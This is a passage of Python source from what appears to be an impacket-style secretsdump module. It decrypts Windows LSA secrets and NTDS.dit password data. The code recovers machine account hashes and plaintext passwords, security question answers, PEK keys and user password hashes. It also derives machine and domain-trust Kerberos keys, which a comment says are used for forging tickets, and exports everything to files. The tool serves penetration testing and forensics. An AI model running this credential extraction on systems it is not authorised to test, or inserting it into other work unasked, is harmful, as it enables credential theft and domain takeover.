            secret = "dpapi_machinekey:0x{0}\ndpapi_userkey:0x{1}".format( hexlify(dpapi['MachineKey']).decode('latin-1'),
                                                               hexlify(dpapi['UserKey']).decode('latin-1'))
        elif upperName.startswith('$MACHINE.ACC'):
            # compute MD4 of the secret.. yes.. that is the nthash? :-o
            md4 = MD4.new()
            md4.update(secretItem)
            machine = None
            domain = None
            if hasattr(self.__remoteOps, 'getMachineNameAndDomain'):
                machine, domain = self.__remoteOps.getMachineNameAndDomain()
            if not machine or not domain:
                # Offline mode: try to get domain/machine from SECURITY hive
                salt = self.__getMachineKerberosSaltOffline()
                if salt != b'':
                    # Parse salt format: {REALM}host{hostname.fqdn}
                    salt_str = salt.decode('utf-8')
                    host_idx = salt_str.find('host')
                    if host_idx > 0:
                        realm = salt_str[:host_idx]
                        fqdn = salt_str[host_idx + 4:]
                        domain = realm.split('.')[0] if '.' in realm else realm
                        machine = fqdn.split('.')[0].upper() if '.' in fqdn else fqdn.upper()
            if machine and domain:
                printname = "%s\\%s$" % (domain, machine)
                secret = "%s\\%s$:%s:%s:::" % (domain, machine, hexlify(ntlm.LMOWFv1('','')).decode('utf-8'),
                                               hexlify(md4.digest()).decode('utf-8'))
            else:
                printname = "$MACHINE.ACC"
                secret = "$MACHINE.ACC: %s:%s" % (hexlify(ntlm.LMOWFv1('','')).decode('utf-8'),
                                                  hexlify(md4.digest()).decode('utf-8'))
            # Attempt to calculate and print Kerberos keys
            if not self.__printMachineKerberos(secretItem, printname):
                LOG.debug('Could not calculate machine account Kerberos keys, only printing plain password (hex encoded)')
            # Always print plaintext anyway since this may be needed for some popular usecases
            extrasecret = "%s:plain_password_hex:%s" % (printname, hexlify(secretItem).decode('utf-8'))
            self.__secretItems.append(extrasecret)
            self.__perSecretCallback(LSASecrets.SECRET_TYPE.LSA, extrasecret)
        elif re.match(r'^L\$_SQSA_(S-[0-9]-[0-9]-([0-9])+-([0-9])+-([0-9])+-([0-9])+-([0-9])+)$', upperName) is not None:
            # Decode stored security questions
            sid = re.search(r'^L\$_SQSA_(S-[0-9]-[0-9]-([0-9])+-([0-9])+-([0-9])+-([0-9])+-([0-9])+)$', upperName).group(1)
            try:
                strDecoded = secretItem.decode('utf-16le').replace('\xa0',' ')
                strDecoded = json.loads(strDecoded)
            except:
                pass
            else:
                output = []
                if strDecoded['version'] == 1:
                    output.append(" - Version : %d" % strDecoded['version'])
                    for qk in strDecoded['questions']:
                        output.append(" | Question: %s" % qk['question'])
                        output.append(" | |--> Answer: %s" % qk['answer'])
                    output = '\n'.join(output)
                    secret = 'Security Questions for user %s: \n%s' % (sid, output)
                else:
                    LOG.warning("Unknown SQSA version (%s), please open an issue with the following data so we can add a parser for it." % str(strDecoded['version']))
                    LOG.warning("Don't forget to remove sensitive content before sending the data in a Github issue.")
                    secret = json.dumps(strDecoded, indent=4)

        if secret != '':
            printableSecret = secret
            self.__secretItems.append(secret)
            self.__perSecretCallback(LSASecrets.SECRET_TYPE.LSA, printableSecret)
        else:
            # Default print, hexdump
            printableSecret  = '%s:%s' % (name, hexlify(secretItem).decode('utf-8'))
            self.__secretItems.append(printableSecret)
            # If we're using the default callback (ourselves), we print the hex representation. If not, the
            # user will need to decide what to do.
            if self.__module__ == self.__perSecretCallback.__module__:
                hexdump(secretItem)
            self.__perSecretCallback(LSASecrets.SECRET_TYPE.LSA_RAW, printableSecret)

    def __getMachineKerberosSaltOffline(self):
        """Compute Kerberos salt from SECURITY hive Policy values (offline mode).
        Reads PolDnDDN (domain FQDN) and PolAcDmN (machine name) which are stored
        as LSA_UNICODE_STRING structures."""
        try:
            dnDdnValue = self.getValue('\\Policy\\PolDnDDN\\default')
            acDmNValue = self.getValue('\\Policy\\PolAcDmN\\default')
            if dnDdnValue is None or acDmNValue is None:
                return b''

            # LSA_UNICODE_STRING: USHORT Length, USHORT MaxLength, ULONG Padding, then UTF-16LE data
            def decode_lsa_unicode(raw):
                if len(raw) < 8:
                    return ''
                length = unpack('<H', raw[:2])[0]
                return raw[8:8 + length].decode('utf-16-le').rstrip('\x00')

            domain = decode_lsa_unicode(dnDdnValue[1])
            machine = decode_lsa_unicode(acDmNValue[1])
            if not domain or not machine:
                return b''

            host = machine.lower().rstrip('$')
            salt = b'%shost%s.%s' % (domain.upper().encode('utf-8'), host.encode('utf-8'), domain.lower().encode('utf-8'))
            return salt
        except Exception:
            LOG.debug('Exception computing offline Kerberos salt', exc_info=True)
            return b''

    def __printMachineKerberos(self, rawsecret, machinename):
        # Attempt to create Kerberos keys from machine account (if possible)
        salt = b''
        if hasattr(self.__remoteOps, 'getMachineKerberosSalt'):
            salt = self.__remoteOps.getMachineKerberosSalt()
        if salt == b'':
            # Offline mode: derive salt from SECURITY hive registry values
            salt = self.__getMachineKerberosSaltOffline()
        if salt == b'':
            return False

        allciphers = [
            int(constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value),
            int(constants.EncryptionTypes.aes128_cts_hmac_sha1_96.value),
            int(constants.EncryptionTypes.des_cbc_md5.value)
        ]
        # Ok, so the machine account password is in raw UTF-16, BUT can contain any amount
        # of invalid unicode characters.
        # This took me (Dirk-jan) way too long to figure out, but apparently Microsoft
        # implicitly replaces those when converting utf-16 to utf-8.
        # When we use the same method we get the valid password -> key mapping :)
        rawsecret = rawsecret.decode('utf-16-le', 'replace').encode('utf-8', 'replace')
        for etype in allciphers:
            try:
                key = string_to_key(etype, rawsecret, salt, None)
            except Exception:
                LOG.debug('Exception', exc_info=True)
                raise
            typename = NTDSHashes.KERBEROS_TYPE[etype]
            secret = "%s:%s:%s" % (machinename, typename, hexlify(key.contents).decode('utf-8'))
            self.__secretItems.append(secret)
            self.__perSecretCallback(LSASecrets.SECRET_TYPE.LSA_KERBEROS, secret)
        return True

    def dumpSecrets(self):
        if self.__securityFile is None:
            # No SECURITY file provided
            return

        LOG.info('Dumping LSA Secrets')

        # Let's first see if there are cached entries
        keys = self.enumKey('\\Policy\\Secrets')
        if keys is None:
            # No entries
            return
        try:
            # Remove unnecessary value
            keys.remove(b'NL$Control')
        except:
            pass

        if self.__LSAKey == b'':
            self.__getLSASecretKey()

        for key in keys:
            LOG.debug('Looking into %s' % key)
            valueTypeList = ['CurrVal']
            # Check if old LSA secrets values are also need to be shown
            if self.__history:
                valueTypeList.append('OldVal')

            for valueType in valueTypeList:
                isHistory = False
                value = self.getValue('\\Policy\\Secrets\\{}\\{}\\default'.format(key,valueType))
                if value is not None and value[1] != 0:
                    if self.__vistaStyle is True:
                        record = LSA_SECRET(value[1])
                        tmpKey = self.__sha256(self.__LSAKey, record['EncryptedData'][:32])
                        plainText = self.__cryptoCommon.decryptAES(tmpKey, record['EncryptedData'][32:])
                        record = LSA_SECRET_BLOB(plainText)
                        secret = record['Secret']
                    else:
                        secret = self.__decryptSecret(self.__LSAKey, value[1])

                    # If this is an OldVal secret, let's append '_history' to be able to distinguish it and
                    # also be consistent with NTDS history
                    if valueType == 'OldVal':
                        key += '_history'
                        isHistory = True
                    self.__printSecret(key, secret, isHistory)

    def exportSecrets(self, baseFileName, openFileFunc = None):
        if len(self.__secretItems) > 0:
            fileName = baseFileName+'.secrets'
            fd = openFile(fileName, openFileFunc=openFileFunc)
            for item in self.__secretItems:
                fd.write(item+'\n')
            fd.close()
            return fileName

    def exportCached(self, baseFileName, openFileFunc = None):
        if len(self.__cachedItems) > 0:
            fileName = baseFileName+'.cached'
            fd = openFile(fileName, openFileFunc=openFileFunc)
            for item in self.__cachedItems:
                fd.write(item+'\n')
            fd.close()
            return fileName


class ResumeSessionMgrInFile(object):
    def __init__(self, resumeFileName=None):
        self.__resumeFileName = resumeFileName
        self.__resumeFile = None
        self.__hasResumeData = resumeFileName is not None

    def hasResumeData(self):
        return self.__hasResumeData

    def clearResumeData(self):
        self.endTransaction()
        if self.__resumeFileName and os.path.isfile(self.__resumeFileName):
            os.remove(self.__resumeFileName)

    def writeResumeData(self, data):
        # self.beginTransaction() must be called first, but we are aware of performance here, so we avoid checking that
        self.__resumeFile.seek(0, 0)
        self.__resumeFile.truncate(0)
        self.__resumeFile.write(data.encode())
        self.__resumeFile.flush()

    def getResumeData(self):
        try:
            self.__resumeFile = open(self.__resumeFileName,'rb')
        except Exception as e:
            raise Exception('Cannot open resume session file name %s' % str(e))
        resumeSid = self.__resumeFile.read()
        self.__resumeFile.close()
        # Truncate and reopen the file as wb+
        self.__resumeFile = open(self.__resumeFileName,'wb+')
        return resumeSid.decode('utf-8')

    def getFileName(self):
        return self.__resumeFileName

    def beginTransaction(self):
        if not self.__resumeFileName:
            self.__resumeFileName = 'sessionresume_%s' % ''.join(random.choice(string.ascii_letters) for _ in range(8))
            LOG.debug('Session resume file will be %s' % self.__resumeFileName)
        if not self.__resumeFile:
            try:
                self.__resumeFile = open(self.__resumeFileName, 'wb+')
            except Exception as e:
                raise Exception('Cannot create "%s" resume session file: %s' % (self.__resumeFileName, str(e)))

    def endTransaction(self):
        if self.__resumeFile:
            self.__resumeFile.close()
            self.__resumeFile = None


def _parse_trust_auth_info(blob):
    # [MS-ADTS] 6.1.6.9.1 trustAuthInfo -> (current_key, previous_key) cleartext
    offAuth = unpack('<I', blob[4:8])[0]
    offPrev = unpack('<I', blob[8:12])[0]
    auth = blob[offAuth:offPrev]
    prev = blob[offPrev:]
    curLen = unpack('<I', auth[12:16])[0]
    currentKey = auth[16:16 + curLen]
    prevLen = unpack('<I', prev[12:16])[0]
    previousKey = prev[16:16 + prevLen]
    return currentKey, previousKey


_TRUST_KERBEROS_TYPE = {17: 'aes128-cts-hmac-sha1-96', 18: 'aes256-cts-hmac-sha1-96'}

# Attribute identifiers replicated for a trustedDomain object via DRSUAPI.
TRUST_ATTRTYP_TO_ATTID = {
    'trustPartner': '1.2.840.113556.1.4.133',
    'trustAuthIncoming': '1.2.840.113556.1.4.129',
    'trustAuthOutgoing': '1.2.840.113556.1.4.135',
}
# Fallback mapping when the prefix table does not let us resolve the OID.
TRUST_NAME_TO_ATTRTYP = {
    'trustPartner': 0x90085,
    'trustAuthIncoming': 0x90081,
    'trustAuthOutgoing': 0x90087,
}


def _derive_trust_kerberos_keys(rawSecret, domain, partner, isIncoming, partnerFlat=None, localFlat=None):
    # Two keys can be derived from the same trust secret, differing only by salt:
    #  - salt_fqdn ({REALM_FQDN}krbtgt{PARTNER_FQDN}): the inter-realm key used on the wire to
    #    encrypt/sign cross-realm referral tickets (what mimikatz/tdo_dump emit, used for forging).
    #  - salt_nb   ({REALM_FQDN}krbtgt{FLAT}): the trust account (<FLAT>$) login key, where FLAT is
    #    the NetBIOS/flat name of the partner (incoming) or of the local domain (outgoing). The flat
    #    name is an independent AD attribute, so it must be the authoritative value; when it is not
    #    available the trust account key is omitted rather than guessed from the DNS label.
    if isIncoming:
        flat = partnerFlat
        salt_fqdn = ('%skrbtgt%s' % (domain.upper(), partner.upper())).encode('utf-8')
        salt_nb = ('%skrbtgt%s' % (domain.upper(), flat.upper())).encode('utf-8') if flat else None
    else:
        flat = localFlat
        salt_fqdn = ('%skrbtgt%s' % (partner.upper(), domain.upper())).encode('utf-8')
        salt_nb = ('%skrbtgt%s' % (partner.upper(), flat.upper())).encode('utf-8') if flat else None
    secret = rawSecret.decode('utf-16-le', 'replace').encode('utf-8', 'replace')
    out = []
    for etype in (int(constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value),
                  int(constants.EncryptionTypes.aes128_cts_hmac_sha1_96.value)):
        keyFqdn = string_to_key(etype, secret, salt_fqdn, None)
        out.append((_TRUST_KERBEROS_TYPE[etype], hexlify(keyFqdn.contents).decode('utf-8')))
        if salt_nb is not None:
            keyNb = string_to_key(etype, secret, salt_nb, None)
            out.append((_TRUST_KERBEROS_TYPE[etype] + ' (trust account)', hexlify(keyNb.contents).decode('utf-8')))
    return out


def _format_trust_secrets(partner, rawSecret, domain, isIncoming, previous=False, justNTLM=False, partnerFlat=None, localFlat=None):
    # Returns the output lines for one trust key (RC4, plus AES256/AES128 unless justNTLM).
    # previous=True labels the trustAuthInfo PreviousValue (the trust's old password).
    direction = 'Incoming' if isIncoming else 'Outgoing'
    if previous:
        direction += ', previous'
    ntHash = hexlify(MD4.new(rawSecret).digest()).decode('utf-8')
    lines = ['%s (%s):rc4_hmac:%s' % (partner, direction, ntHash)]
    if not justNTLM:
        for typename, keyHex in _derive_trust_kerberos_keys(rawSecret, domain, partner, isIncoming, partnerFlat=partnerFlat, localFlat=localFlat):
            lines.append('%s (%s):%s:%s' % (partner, direction, typename, keyHex))
    return lines


def _getDomainFQDNFromSecurityHive(securityHiveFile):
    # PolDnDDN stores the local domain FQDN as an LSA_UNICODE_STRING, in cleartext, so it can be
    # read from an offline SECURITY hive without the boot key.
    def decode_lsa_unicode(raw):
        if len(raw) < 8:
            return ''
        length = unpack('<H', raw[:2])[0]
        return raw[8:8 + length].decode('utf-16-le').rstrip('\x00')

    try:
        registry = OfflineRegistry(securityHiveFile, mode='rb')
        dnDdnValue = registry.getValue('\\Policy\\PolDnDDN\\default')
        if dnDdnValue is None:
            return None
        domain = decode_lsa_unicode(dnDdnValue[1])
        return domain or None
    except Exception:
        LOG.debug('Exception reading domain FQDN from SECURITY hive', exc_info=True)
        return None


class NTDSHashes:
    class MissingPekIndex(Exception):
        pass

    class SECRET_TYPE:
        NTDS = 0
        NTDS_CLEARTEXT = 1
        NTDS_KERBEROS = 2

    NAME_TO_INTERNAL = {
        'uSNCreated':b'ATTq131091',
        'uSNChanged':b'ATTq131192',
        'name':b'ATTm3',
        'objectGUID':b'ATTk589826',
        'objectSid':b'ATTr589970',
        'userAccountControl':b'ATTj589832',
        'primaryGroupID':b'ATTj589922',
        'accountExpires':b'ATTq589983',
        'logonCount':b'ATTj589993',
        'sAMAccountName':b'ATTm590045',
        'sAMAccountType':b'ATTj590126',
        'lastLogonTimestamp':b'ATTq591520',
        'lastLogon':b'ATTq589876',
        'userPrincipalName':b'ATTm590480',
        'unicodePwd':b'ATTk589914',
        'dBCSPwd':b'ATTk589879',
        'ntPwdHistory':b'ATTk589918',
        'lmPwdHistory':b'ATTk589984',
        'pekList':b'ATTk590689',
        'supplementalCredentials':b'ATTk589949',
        'pwdLastSet':b'ATTq589920',
        'instanceType':b'ATTj131073',
        'trustPartner':b'ATTm589957',
        'flatName':b'ATTm590335',
        'nETBIOSName':b'ATTm589911',
        'dnsRoot':b'ATTm589852',
        'trustAuthIncoming':b'ATTk589953',
        'trustAuthOutgoing':b'ATTk589959',
    }

    NAME_TO_ATTRTYP = {
        'userPrincipalName': 0x90290,
        'sAMAccountName': 0x900DD,
        'unicodePwd': 0x9005A,
        'dBCSPwd': 0x90037,
        'ntPwdHistory': 0x9005E,
        'lmPwdHistory': 0x900A0,
        'supplementalCredentials': 0x9007D,
        'objectSid': 0x90092,
        'userAccountControl':0x90008,
    }

    ATTRTYP_TO_ATTID = {
        'userPrincipalName': '1.2.840.113556.1.4.656',
        'sAMAccountName': '1.2.840.113556.1.4.221',
        'unicodePwd': '1.2.840.113556.1.4.90',
        'dBCSPwd': '1.2.840.113556.1.4.55',
        'ntPwdHistory': '1.2.840.113556.1.4.94',
        'lmPwdHistory': '1.2.840.113556.1.4.160',
        'supplementalCredentials': '1.2.840.113556.1.4.125',
        'objectSid': '1.2.840.113556.1.4.146',
        'pwdLastSet': '1.2.840.113556.1.4.96',
        'userAccountControl':'1.2.840.113556.1.4.8',
    }

    KERBEROS_TYPE = {
        1:'dec-cbc-crc',
        3:'des-cbc-md5',
        17:'aes128-cts-hmac-sha1-96',
        18:'aes256-cts-hmac-sha1-96',
        0xffffff74:'rc4_hmac',
    }

    INTERNAL_TO_NAME = dict((v,k) for k,v in NAME_TO_INTERNAL.items())

    SAM_NORMAL_USER_ACCOUNT = 0x30000000
    SAM_MACHINE_ACCOUNT     = 0x30000001
    SAM_TRUST_ACCOUNT       = 0x30000002

    ACCOUNT_TYPES = ( SAM_NORMAL_USER_ACCOUNT, SAM_MACHINE_ACCOUNT, SAM_TRUST_ACCOUNT)

    class PEKLIST_ENC(Structure):
        structure = (
            ('Header','8s=b""'),
            ('KeyMaterial','16s=b""'),
            ('EncryptedPek',':'),
        )

    class PEKLIST_PLAIN(Structure):
        structure = (
            ('Header','32s=b""'),
            ('DecryptedPek',':'),
        )

    class PEK_KEY(Structure):
        structure = (
            ('Header','1s=b""'),
            ('Padding','3s=b""'),
            ('Key','16s=b""'),
        )

    class CRYPTED_HASH(Structure):
        structure = (
            ('Header','8s=b""'),
            ('KeyMaterial','16s=b""'),
            ('EncryptedHash','16s=b""'),
        )

    class CRYPTED_HASHW16(Structure):
        structure = (
            ('Header','8s=b""'),
            ('KeyMaterial','16s=b""'),
            ('Unknown','<L=0'),
            ('EncryptedHash', ':'),
        )

    class CRYPTED_HISTORY(Structure):
        structure = (
            ('Header','8s=b""'),
            ('KeyMaterial','16s=b""'),
            ('EncryptedHash',':'),
        )

    class CRYPTED_BLOB(Structure):
        structure = (
            ('Header','8s=b""'),
            ('KeyMaterial','16s=b""'),
            ('EncryptedHash',':'),
        )

    def __init__(self, ntdsFile, bootKey, isRemote=False, history=False, noLMHash=True, remoteOps=None,
                 useVSSMethod=False, remoteSSMethodWMINTDS=False, justNTLM=False, pwdLastSet=False, resumeSession=None, outputFileName=None,
                 justUser=None, skipUser=None, ldapFilter=None, printUserStatus=False, localDomainSid=None,
                 trustKeys=False, domainFQDN=None, justTrustKeys=False, securityHive=None,
                 perSecretCallback = lambda secretType, secret : _print_helper(secret),
                 resumeSessionMgr=ResumeSessionMgrInFile):
        self.__bootKey = bootKey
        self.__NTDS = ntdsFile
        # -just-trust-keys implies -trust-keys, but skips the account enumeration entirely.
        self.__justTrustKeys = justTrustKeys
        self.__trustKeys = trustKeys or justTrustKeys
        self.__domainFQDN = domainFQDN
        self.__securityHive = securityHive
        self.__history = history
        self.__noLMHash = noLMHash
        self.__useVSSMethod = useVSSMethod
        self.__remoteSSMethodWMINTDS = remoteSSMethodWMINTDS
        self.__remoteOps = remoteOps
        self.__pwdLastSet = pwdLastSet
        self.__printUserStatus = printUserStatus
        self.__localDomainSid = localDomainSid
        if self.__NTDS is not None:
            self.__ESEDB = ESENT_DB(ntdsFile, isRemote = isRemote)
            self.__cursor = self.__ESEDB.openTable('datatable')
        self.__tmpUsers = list()
        self.__PEK = list()
        self.__cryptoCommon = CryptoCommon()
        self.__kerberosKeys = OrderedDict()
        self.__clearTextPwds = OrderedDict()
        self.__justNTLM = justNTLM
        self.__resumeSession = resumeSessionMgr(resumeSession)
        self.__outputFileName = outputFileName
        self.__justUser = justUser
        self.__ldapFilter = ldapFilter
        self.__skipUser = skipUser
        self.__perSecretCallback = perSecretCallback

		# these are all the columns that we need to get the secrets.
		# If in the future someone finds other columns containing interesting things please extend ths table.
        self.__filter_tables_usersecret = {
            self.NAME_TO_INTERNAL['objectSid'] : 1,
            self.NAME_TO_INTERNAL['dBCSPwd'] : 1,
            self.NAME_TO_INTERNAL['name'] : 1,
            self.NAME_TO_INTERNAL['sAMAccountType'] : 1,
            self.NAME_TO_INTERNAL['unicodePwd'] : 1,
            self.NAME_TO_INTERNAL['sAMAccountName'] : 1,
            self.NAME_TO_INTERNAL['userPrincipalName'] : 1,
            self.NAME_TO_INTERNAL['ntPwdHistory'] : 1,
            self.NAME_TO_INTERNAL['lmPwdHistory'] : 1,
            self.NAME_TO_INTERNAL['pwdLastSet'] : 1,
            self.NAME_TO_INTERNAL['userAccountControl'] : 1,
            self.NAME_TO_INTERNAL['supplementalCredentials'] : 1,
            self.NAME_TO_INTERNAL['pekList'] : 1,

        }

    @classmethod
    def __getOfflineDatatableSidComponents(cls, objectSid, minimumSubAuthorityCount, context):
        try:
            sid = LDAP_SID(data=unhexlify(objectSid))
            canonicalSid = sid.formatCanonical().split('-')
        except Exception as e:
            LOG.debug('Failed to parse %s while normalizing an offline datatable SID: %s', context, e)
            return None

        # TODO: Offline datatable objectSid values in our samples only reconcile the
        # domain root/pekList row with account rows when the final subauthority is
        # interpreted as big-endian. Keep this mixed decoding limited to offline
        # datatable SID normalization for NTDS row filtering until the on-disk
        # encoding/parsing mismatch is better understood.
        if sid['SubAuthorityCount'] < minimumSubAuthorityCount:
            LOG.debug('Ignoring unexpected %s without the expected domain SID shape: %s', context,
                      sid.formatCanonical())
            return None

        subAuthorities = sid['SubAuthority']
        canonicalSid[-1] = str(unpack('>L', subAuthorities[-4:])[0])
        return canonicalSid

    @classmethod
    def __getAccountDomainSid(cls, objectSid):
        sidComponents = cls.__getOfflineDatatableSidComponents(objectSid, 5, 'account objectSid')
        if sidComponents is None:
            return None
        return '-'.join(sidComponents[:-1])

    @classmethod
    def __getPekListDomainSid(cls, objectSid):
        sidComponents = cls.__getOfflineDatatableSidComponents(objectSid, 4, 'pekList objectSid')
        if sidComponents is None:
            return None
        return '-'.join(sidComponents)

    @classmethod
    def getLocalDomainSid(cls, ntdsFile, isRemote=False):
        if ntdsFile is None:
            return None

        eseDB = ESENT_DB(ntdsFile, isRemote=isRemote)
        try:
            cursor = eseDB.openTable('datatable')
            filter_tables = {
                cls.NAME_TO_INTERNAL['objectSid']: 1,
                cls.NAME_TO_INTERNAL['pekList']: 1,
            }

            while True:
                try:
                    record = eseDB.getNextRow(cursor, filter_tables=filter_tables)
                except Exception:
                    LOG.error('Error while calling getNextRow() for local domain SID resolution, trying the next one')
                    continue

                if record is None:
                    return None

                if record[cls.NAME_TO_INTERNAL['pekList']] is None:
                    continue

                objectSid = record[cls.NAME_TO_INTERNAL['objectSid']]
                if objectSid is None:
                    return None

                return cls.__getPekListDomainSid(objectSid)
        finally:
            eseDB.close()

    def __isLocalDomainAccount(self, record):
        if record[self.NAME_TO_INTERNAL['sAMAccountType']] not in self.ACCOUNT_TYPES:
            return False

        if self.__localDomainSid is None:
            return True

        objectSid = record[self.NAME_TO_INTERNAL['objectSid']]
        if objectSid is None:
            return False

        return self.__getAccountDomainSid(objectSid) == self.__localDomainSid

    def getResumeSessionFile(self):
        return self.__resumeSession.getFileName()

    def __getPek(self):
        LOG.info('Searching for pekList, be patient')
        peklist = None
        while True:
            try:
                record = self.__ESEDB.getNextRow(self.__cursor, filter_tables=self.__filter_tables_usersecret)
            except:
                LOG.error('Error while calling getNextRow(), trying the next one')
                continue

            if record is None:
                break
            elif record[self.NAME_TO_INTERNAL['pekList']] is not None:
                peklist =  unhexlify(record[self.NAME_TO_INTERNAL['pekList']])
                break
            elif self.__isLocalDomainAccount(record):
                # Okey.. we found some users, but we're not yet ready to process them.
                # Let's just store them in a temp list
                self.__tmpUsers.append(record)

        if peklist is not None:
            encryptedPekList = self.PEKLIST_ENC(peklist)
            if encryptedPekList['Header'][:4] == b'\x02\x00\x00\x00':
                # Up to Windows 2012 R2 looks like header starts this way
                md5 = hashlib.new('md5')
                md5.update(self.__bootKey)
                for i in range(1000):
                    md5.update(encryptedPekList['KeyMaterial'])
                tmpKey = md5.digest()
                rc4 = ARC4.new(tmpKey)
                decryptedPekList = self.PEKLIST_PLAIN(rc4.encrypt(encryptedPekList['EncryptedPek']))
                PEKLen = len(self.PEK_KEY())
                for i in range(len( decryptedPekList['DecryptedPek'] ) // PEKLen ):
                    cursor = i * PEKLen
                    pek = self.PEK_KEY(decryptedPekList['DecryptedPek'][cursor:cursor+PEKLen])
                    LOG.info("PEK # %d found and decrypted: %s", i, hexlify(pek['Key']).decode('utf-8'))
                    self.__PEK.append(pek['Key'])

            elif encryptedPekList['Header'][:4] == b'\x03\x00\x00\x00':
                # Windows 2016 TP4 header starts this way
                # Encrypted PEK Key seems to be different, but actually similar to decrypting LSA Secrets.
                # using AES:
                # Key: the bootKey
                # CipherText: PEKLIST_ENC['EncryptedPek']
                # IV: PEKLIST_ENC['KeyMaterial']
                decryptedPekList = self.PEKLIST_PLAIN(
                    self.__cryptoCommon.decryptAES(self.__bootKey, encryptedPekList['EncryptedPek'],
                                                   encryptedPekList['KeyMaterial']))

                # PEK list entries take the form:
                #   index (4 byte LE int), PEK (16 byte key)
                # the entries are in ascending order, and the list is terminated
                # by an entry with a non-sequential index (08080808 observed)
                pos, cur_index = 0, 0
                while True:
                    pek_entry = decryptedPekList['DecryptedPek'][pos:pos+20]
                    if len(pek_entry) < 20: break # if list truncated, should not happen
                    index, pek = unpack('<L16s', pek_entry)
                    if index != cur_index: break # break on non-sequential index
                    self.__PEK.append(pek)
                    LOG.info("PEK # %d found and decrypted: %s", index, hexlify(pek).decode('utf-8'))
                    cur_index += 1
                    pos += 20

    def __removeRC4Layer(self, cryptedHash):
        md5 = hashlib.new('md5')
        # PEK index can be found on header of each ciphered blob (pos 8-10)
        md5.update(self.__getPekFromHeader(cryptedHash['Header']))
        md5.update(cryptedHash['KeyMaterial'])
        tmpKey = md5.digest()
        rc4 = ARC4.new(tmpKey)
        plainText = rc4.encrypt(cryptedHash['EncryptedHash'])

        return plainText

    def __getPekFromHeader(self, header):
        # PEK index can be found on header of each ciphered blob (pos 8-10).
        pekIndex = int(hexlify(header)[8:10], 16)
        if pekIndex >= len(self.__PEK):
            raise self.MissingPekIndex('Encrypted secret references PEK index %d, but only %d PEK entries are available' %
                                       (pekIndex, len(self.__PEK)))

        return self.__PEK[pekIndex]

    def __removeDESLayer(self, cryptedHash, rid):
        Key1,Key2 = self.__cryptoCommon.deriveKey(int(rid))

        Crypt1 = DES.new(Key1, DES.MODE_ECB)
        Crypt2 = DES.new(Key2, DES.MODE_ECB)

        decryptedHash = Crypt1.decrypt(cryptedHash[:8]) + Crypt2.decrypt(cryptedHash[8:])

        return decryptedHash

    @staticmethod
    def __fileTimeToDateTime(t):
        t -= 116444736000000000
        t //= 10000000
        if t < 0:
            return 'never'
        else:
            dt = datetime.fromtimestamp(t)
            return dt.strftime("%Y-%m-%d %H:%M")

    def __decryptSupplementalInfo(self, record, prefixTable=None, keysFile=None, clearTextFile=None):
        # This is based on [MS-SAMR] 2.2.10 Supplemental Credentials Structures
        haveInfo = False
        LOG.debug('Entering NTDSHashes.__decryptSupplementalInfo')
        if self.__useVSSMethod is True or self.__remoteSSMethodWMINTDS is True:
            if record[self.NAME_TO_INTERNAL['supplementalCredentials']] is not None:
                if len(unhexlify(record[self.NAME_TO_INTERNAL['supplementalCredentials']])) > 24:
                    if record[self.NAME_TO_INTERNAL['userPrincipalName']] is not None:
                        domain = record[self.NAME_TO_INTERNAL['userPrincipalName']].split('@')[-1]
                        userName = '%s\\%s' % (domain, record[self.NAME_TO_INTERNAL['sAMAccountName']])
                    else:
                        userName = '%s' % record[self.NAME_TO_INTERNAL['sAMAccountName']]
                    cipherText = self.CRYPTED_BLOB(unhexlify(record[self.NAME_TO_INTERNAL['supplementalCredentials']]))

                    if cipherText['Header'][:4] == b'\x13\x00\x00\x00':
                        # Win2016 TP4 decryption is different
                        plainText = self.__cryptoCommon.decryptAES(self.__getPekFromHeader(cipherText['Header']),
                                                                   cipherText['EncryptedHash'][4:],
                                                                   cipherText['KeyMaterial'])
                        haveInfo = True
                    else:
                        plainText = self.__removeRC4Layer(cipherText)
                        haveInfo = True
        else:
            domain = None
            userName = None
            replyVersion = 'V%d' % record['pdwOutVersion']
            for attr in record['pmsgOut'][replyVersion]['pObjects']['Entinf']['AttrBlock']['pAttr']:
                try:
                    attId = drsuapi.OidFromAttid(prefixTable, attr['attrTyp'])
                    LOOKUP_TABLE = self.ATTRTYP_TO_ATTID
                except Exception as e:
                    LOG.debug('Failed to execute OidFromAttid with error %s' % e)
                    LOG.debug('Exception', exc_info=True)
                    # Fallbacking to fixed table and hope for the best
                    attId = attr['attrTyp']
                    LOOKUP_TABLE = self.NAME_TO_ATTRTYP

                if attId == LOOKUP_TABLE['userPrincipalName']:
                    if attr['AttrVal']['valCount'] > 0:
                        try:
                            domain = b''.join(attr['AttrVal']['pAVal'][0]['pVal']).decode('utf-16le').split('@')[-1]
                        except:
                            domain = None
                    else:
                        domain = None
                elif attId == LOOKUP_TABLE['sAMAccountName']:
                    if attr['AttrVal']['valCount'] > 0:
                        try:
                            userName = b''.join(attr['AttrVal']['pAVal'][0]['pVal']).decode('utf-16le')
                        except:
                            LOG.error(
                                'Cannot get sAMAccountName for %s' % record['pmsgOut'][replyVersion]['pNC']['StringName'][:-1])
                            userName = 'unknown'
                    else:
                        LOG.error('Cannot get sAMAccountName for %s' % record['pmsgOut'][replyVersion]['pNC']['StringName'][:-1])
                        userName = 'unknown'
                if attId == LOOKUP_TABLE['supplementalCredentials']:
                    if attr['AttrVal']['valCount'] > 0:
                        blob = b''.join(attr['AttrVal']['pAVal'][0]['pVal'])
                        plainText = drsuapi.DecryptAttributeValue(self.__remoteOps.getDrsr(), blob)
                        if len(plainText) > 24:
                            haveInfo = True
            if domain is not None:
                userName = '%s\\%s' % (domain, userName)

        if haveInfo is True:
            try:
                _, propertyCount, propertiesData = samr.unpack_user_properties(plainText)
            except:
                # On some old w2k3 there might be user properties that don't
                # match [MS-SAMR] structure, discarding them
                return
            for _ in range(propertyCount):
                try:
                    userProperty = samr.USER_PROPERTY(propertiesData)
                except Exception:
                    LOG.debug(
                        'Malformed supplemental credential property for %s, discarding the remaining data',
                        userName,
                        exc_info=True,
                    )
                    return
                propertiesData = propertiesData[len(userProperty):]
                # For now, we will only process Newer Kerberos Keys and CLEARTEXT
                if userProperty['PropertyName'].decode('utf-16le') == 'Primary:Kerberos-Newer-Keys':
                    propertyValueBuffer = unhexlify(userProperty['PropertyValue'])
                    kerbStoredCredentialNew = samr.KERB_STORED_CREDENTIAL_NEW(propertyValueBuffer)
                    data = kerbStoredCredentialNew['Buffer']
                    for credential in range(kerbStoredCredentialNew['CredentialCount']):
                        keyDataNew = samr.KERB_KEY_DATA_NEW(data)
                        data = data[len(keyDataNew):]
